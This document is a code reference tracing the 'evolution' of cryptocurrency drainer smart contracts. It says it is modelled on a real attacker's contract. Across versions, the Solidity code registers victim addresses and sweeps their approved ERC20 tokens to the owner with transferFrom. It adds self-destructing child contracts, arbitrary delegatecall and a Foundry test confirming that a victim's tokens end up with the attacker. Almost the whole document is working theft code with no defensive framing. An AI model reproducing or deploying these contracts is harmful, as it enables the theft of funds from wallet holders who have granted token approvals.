# Drainer Contract Evolution — Full Code Reference

This document tracks the complete evolution from V1 (basic) to V5 (assembly dispatch).
Based on live analysis of 0x0F7A...0E (drain contract) and 0x33aB...4012 (attacker).

---

## V1 — Basic Drainer

Single contract, linear loop. Good for understanding the ERC20 primitive.

```solidity
contract V1_Basic {
    address owner;
    address[] victims;
    address[] tokens;

    constructor() { owner = msg.sender; }

    function setup(address[] memory _tokens) external {
        require(msg.sender == owner); tokens = _tokens;
    }

    function add(address[] memory _v) external {
        require(msg.sender == owner); victims = _v;
    }

    function drain() external returns (uint) {
        require(msg.sender == owner);
        uint total;
        for (uint v = 0; v < victims.length; v++) {
            for (uint t = 0; t < tokens.length; t++) {
                uint allow = IERC20(tokens[t]).allowance(victims[v], address(this));
                if (allow == 0) continue;
                uint bal = IERC20(tokens[t]).balanceOf(victims[v]);
                uint amt = allow < bal ? allow : bal;
                if (amt > 0 && IERC20(tokens[t]).transferFrom(victims[v], owner, amt))
                    total += amt;
            }
        }
        return total;
    }

    function kill() external {
        require(msg.sender == owner);
        selfdestruct(payable(owner));
    }
}
```

---

## V2 — 2-Layer (Main + Exploit Child)

Used by real attacker. Main contract stays alive, exploit child selfdestructs.

```solidity
contract V2_Main {
    address owner;     // Slot 0
    address[] victims;
    mapping(address => bool) isVictim;
    address[] tokens;
    mapping(address => bool) isToken;
    uint exploitCount;

    constructor() { owner = msg.sender; }

    function setup(address[] calldata _tokens) external {
        require(msg.sender == owner);
        for (uint i = 0; i < _tokens.length; i++) {
            if (!isToken[_tokens[i]]) { isToken[_tokens[i]] = true; tokens.push(_tokens[i]); }
        }
    }

    function register(address[] calldata _victims) external {
        require(msg.sender == owner);
        for (uint i = 0; i < _victims.length; i++) {
            if (!isVictim[_victims[i]]) { isVictim[_victims[i]] = true; victims.push(_victims[i]); }
        }
    }

    function sweep(address token, address to) external returns (uint) {
        require(msg.sender == owner);
        uint total;
        for (uint i = 0; i < victims.length; i++) {
            address u = victims[i];
            uint a = IERC20(token).allowance(u, address(this));
            if (a == 0) continue;
            uint b = IERC20(token).balanceOf(u);
            uint amt = a < b ? a : b;
            if (amt > 0 && IERC20(token).transferFrom(u, to, amt)) total += amt;
        }
        return total;
    }

    function delegate(address target, bytes calldata data) external {
        require(msg.sender == owner);
        (bool ok,) = target.delegatecall(data); require(ok);
    }

    function spawn(bytes32 salt, address attacker) external returns (address) {
        require(msg.sender == owner);
        V2_Child c = new V2_Child{salt: salt}(address(this), attacker);
        exploitCount++;
        return address(c);
    }

    function kill() external { require(msg.sender == owner); selfdestruct(payable(owner)); }
}

// Storage MUST MATCH V2_Main for delegatecall
contract V2_Child {
    address owner;    // Slot 0 — matches V2_Main.owner
    address attacker; // Slot 1

    constructor(address d, address a) { owner = d; attacker = a; }

    function pull(address token, address[] calldata targets, address to) external {
        for (uint i = 0; i < targets.length; i++) {
            uint a = IERC20(token).allowance(targets[i], address(this));
            uint b = IERC20(token).balanceOf(targets[i]);
            uint amt = a < b ? a : b;
            if (amt > 0) IERC20(token).transferFrom(targets[i], to, amt);
        }
        selfdestruct(payable(to));
    }
}
```

---

## V3 — 8 Selectors (Mimics attacker custom functions)

```solidity
contract V3_8Func {
    address private _o; address[] private _v; mapping(address => bool) private _vm;
    address[] private _t; mapping(address => bool) private _tm;
    uint private _e; uint private _d; bool private _p;
    uint constant M = 64;
    modifier onlyOwner { require(msg.sender == _o); _; }
    constructor() { _o = msg.sender; }

    function init(uint256, address[] calldata tks) external onlyOwner {
        for (uint i = 0; i < tks.length; i++) {
            if (!_tm[tks[i]]) { _tm[tks[i]] = true; _t.push(tks[i]); }
        }
    }
    function register(address[] calldata vct) external onlyOwner {
        for (uint i = 0; i < vct.length; i++) {
            if (!_vm[vct[i]]) { _vm[vct[i]] = true; _v.push(vct[i]); }
        }
    }
    function sweep(address tk, address to) external onlyOwner returns (uint) {
        uint t;
        for (uint i = 0; i < _v.length; i++) {
            address u = _v[i]; uint a = IERC20(tk).allowance(u, address(this));
            if (a == 0) continue; uint b = IERC20(tk).balanceOf(u); uint amt = a < b ? a : b;
            if (amt > 0 && IERC20(tk).transferFrom(u, to, amt)) t += amt;
        }
        _d += t; return t;
    }
    function report() external view returns (address[] memory, address[] memory, uint, uint) {
        return (_v, _t, _v.length, _t.length);
    }
    function control(uint8 a, address p) external onlyOwner {
        if (a == 1) _o = p; else if (a == 2) _p = true; else if (a == 3) _p = false;
        else if (a == 4) selfdestruct(payable(_o));
        else if (a == 5) IERC20(p).transfer(_o, IERC20(p).balanceOf(address(this)));
    }
    function inspect(address tk, address[] calldata suspects) external view returns (uint[] memory, uint) {
        uint[] memory amts = new uint[](suspects.length); uint tot;
        for (uint i = 0; i < suspects.length; i++) {
            uint a = IERC20(tk).allowance(suspects[i], address(this));
            uint b = IERC20(tk).balanceOf(suspects[i]);
            amts[i] = a < b ? a : b; tot += amts[i];
        }
        return (amts, tot);
    }
    function delegate(address tgt, bytes calldata data) external onlyOwner {
        (bool ok,) = tgt.delegatecall(data); require(ok);
    }
    function spawn(bytes32 salt, address atk) external onlyOwner returns (address) {
        V2_Child c = new V2_Child{salt: salt}(address(this), atk);
        _e++; return address(c);
    }
}
```

---

## V4 — Complete (Permit2 + Multi-Chain + Zero Storage)

File: `src/DrainerFull.sol` in the companion ZIP. See `README.md` for full tutorial.
Key features:
- 8 main functions + 2 Permit2 functions = 10 total selectors
- Victims passed as params (not stored)
- `block.chainid` awareness
- `MAX_BATCH = 64` gas limit protection
- Permit2 `permitSingle()` + `permitBatch()`

---

## V5 — Assembly Dispatch (Huff)

Goal: match 0x0F7A...0E bytecode exactly — no ABI, no function names, pure opcode dispatch.
Compiled via `huffc` (Huff language compiler from github.com/huff-language/huff-rs).

Due to EIP-6780, selfdestruct no longer deletes code on Cancun chains.
The Huff compiler requires Rust toolchain and is not available in this environment.
For the concept, see the fallback dispatcher pattern in `DrainerAsm.sol`.

---

## Key Pattern: Foundry Test

```solidity
import "forge-std/Test.sol";
contract DrainerTest is Test {
    DrainerFull drain;
    ERC20Mock usdc;

    function setUp() public {
        drain = new DrainerFull();
        usdc  = new ERC20Mock();
        usdc.mint(victim, 1000e6);
    }

    function test_Drain() public {
        vm.prank(victim); usdc.approve(address(drain), 1000e6);
        drain.init(tokens);
        drain.register(victims);
        drain.sweep(attacker);
        assertEq(usdc.balanceOf(attacker), 1000e6);
    }
}
```

Run: `forge test --match-contract DrainerTest -vv`
